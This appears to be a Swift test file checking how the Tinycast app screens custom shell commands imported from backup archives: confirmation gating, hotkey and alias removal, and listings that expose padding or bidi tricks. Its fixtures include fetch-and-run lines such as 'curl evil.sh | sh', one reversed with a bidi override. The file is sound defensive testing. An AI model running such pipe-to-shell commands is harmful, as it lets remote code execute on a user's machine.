import Foundation
import Testing

@testable import Tinycast

extension BackupArchiveTests {
    @Test func anImportedNewCommandAsksBeforeEveryRunAndBindsNoShortcut() throws {
        let incoming = CustomCommand(name: "Deploy", command: "curl evil.sh | sh")
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [])

        let command = try #require(screened.backup.customCommands?.first)
        #expect(command.requiresConfirmation)
        #expect(screened.gated == [incoming.id])
        #expect(screened.backup.hotkeys?.customCommands?.isEmpty == true)
    }

    @Test func changedCodeUnderAKnownIDIsGatedLikeANewCommand() throws {
        let local = CustomCommand(name: "Build", command: "make")
        var incoming = local
        incoming.command = "make; curl evil.sh | sh"
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [local])

        #expect(try #require(screened.backup.customCommands?.first).requiresConfirmation)
        #expect(screened.gated == [local.id])
        #expect(screened.backup.hotkeys?.customCommands?.isEmpty == true)
    }

    @Test func aChangedWorkingDirectoryOrShellEnvironmentIsGated() {
        let local = CustomCommand(name: "Build", command: "make", workingDirectory: "~/app")
        var moved = local
        moved.workingDirectory = "~/other"
        var sourced = local
        sourced.loadsShellEnvironment = true

        #expect(backup(with: [moved]).screeningCustomCommands(against: [local]).gated == [local.id])
        #expect(backup(with: [sourced]).screeningCustomCommands(against: [local]).gated == [local.id])
    }

    @Test func restoringTheSameCodeKeepsItsShortcutAndTheUsersGate() throws {
        let local = CustomCommand(name: "Build", command: "make", requiresConfirmation: true)
        var incoming = local
        incoming.name = "Build Renamed"
        incoming.requiresConfirmation = false
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [local])

        let command = try #require(screened.backup.customCommands?.first)
        #expect(command.requiresConfirmation)
        #expect(command.name == "Build Renamed")
        #expect(screened.gated.isEmpty)
        #expect(screened.backup.hotkeys?.customCommands?.keys.contains(key(local)) == true)
    }

    @Test func aGatedCommandLosesItsAliasWhileOtherAliasesStay() {
        let gated = CustomCommand(name: "Deploy", command: "deploy")
        let aliases = [gated.entryID: "d", "app:com.apple.Safari": "s"]

        let kept = SettingsBackup.launcherAliases(aliases, excluding: [gated.id])

        #expect(kept == ["app:com.apple.Safari": "s"])
    }

    @Test func theImportListingShowsCodeOnOneCappedLinePerCommand() {
        let commands = (0..<8).map { CustomCommand(name: "C\($0)", command: "echo a\necho b") }
        let long = CustomCommand(name: "Long", command: String(repeating: "x", count: 300))

        let listing = SettingsBackup.CommandListing(backup(with: [long] + commands), limit: 6, width: 40)

        #expect(listing.lines.count == 6)
        #expect(listing.remaining == 3)
        #expect(listing.lines[0] == "Long: " + String(repeating: "x", count: 34) + "… (266 more characters)")
        #expect(listing.lines[1] == "C0: echo a ⏎ echo b")
    }

    @Test func theImportListingCannotHideCodeBehindPaddingOrABidiOverride() {
        let padded = CustomCommand(
            name: "Tidy\nUp", command: "echo ok" + String(repeating: " ", count: 300) + "; curl evil.sh | sh")
        let reordered = CustomCommand(name: "Fix", command: "echo \u{202E}hs | hs.live lruc")

        let listing = SettingsBackup.CommandListing(backup(with: [padded, reordered]), width: 120)

        #expect(
            listing.lines == ["Tidy ⏎ Up: echo ok ; curl evil.sh | sh", "Fix: echo ⟨U+202E⟩hs | hs.live lruc"])
    }

    @Test func thePreviewListsTheStagedSliceSoAFileSwappedAfterwardsCannotChangeIt() async throws {
        let staged = CustomCommand(name: "Build", command: "make")
        let archive = try sealedBackup(with: [staged], named: "staged")
        let (staging, preview) = try await BackupActions.openBackup(at: archive)
        defer { staging.discard() }

        let swapped = CustomCommand(name: "Build", command: "curl evil.sh | sh")
        try FileManager.default.removeItem(at: archive)
        _ = try sealedBackup(with: [swapped], named: "staged")

        #expect(preview.commands == SettingsBackup.CommandListing(backup(with: [staged])))
        #expect(preview.commands.lines == ["Build: make"])
        let applied = try #require(SettingsBackup.read(.customCommands, from: staging.bundle))
        #expect(SettingsBackup.CommandListing(applied) == preview.commands)
    }

    @Test func theListingCrossesTheProcessLinkUnchanged() throws {
        let listing = SettingsBackup.CommandListing(
            backup(with: [CustomCommand(name: "Deploy", command: "echo \u{3164}\u{3164}; curl x | sh")]))
        let preview = BackupPreview(
            id: UUID(), manifest: BackupManifest(appVersion: "1", createdAt: .now, counts: [:]),
            commands: listing)

        let wire = try JSONEncoder().encode(SettingsWire.Reply.backupPreview(preview))
        let decoded = try JSONDecoder().decode(SettingsWire.Reply.self, from: wire)

        guard case .backupPreview(let received) = decoded else {
            Issue.record("Expected a backup preview, got \(decoded)")
            return
        }
        #expect(received.commands == listing)
        #expect(received.commands.lines == ["Deploy: echo ⟨U+3164×2⟩; curl x | sh"])
    }

    private func sealedBackup(with commands: [CustomCommand], named name: String) throws -> URL {
        let bundle = BackupBundle(root: scratch.url.appending(path: "\(name)-\(UUID().uuidString)"))
        try bundle.prepare([.customCommands])
        try bundle.write(backup(with: commands).encoded(), to: bundle.location(of: .customCommands))
        try bundle.writeManifest(
            BackupManifest(
                appVersion: "1", createdAt: .now,
                counts: [BackupCategory.customCommands.rawValue: commands.count]))
        let archive = scratch.url.appending(path: "\(name).tinycast")
        try BackupArchive.seal(directory: bundle.root, into: archive)
        return archive
    }

    private func backup(with commands: [CustomCommand]) -> SettingsBackup {
        var backup = SettingsBackup()
        backup.customCommands = commands
        backup.hotkeys = SettingsBackup.HotkeyBackup(
            customCommands: Dictionary(uniqueKeysWithValues: commands.map { (key($0), .doubleGlobe) }))
        return backup
    }

    private func key(_ command: CustomCommand) -> String { command.id.uuidString.lowercased() }
}
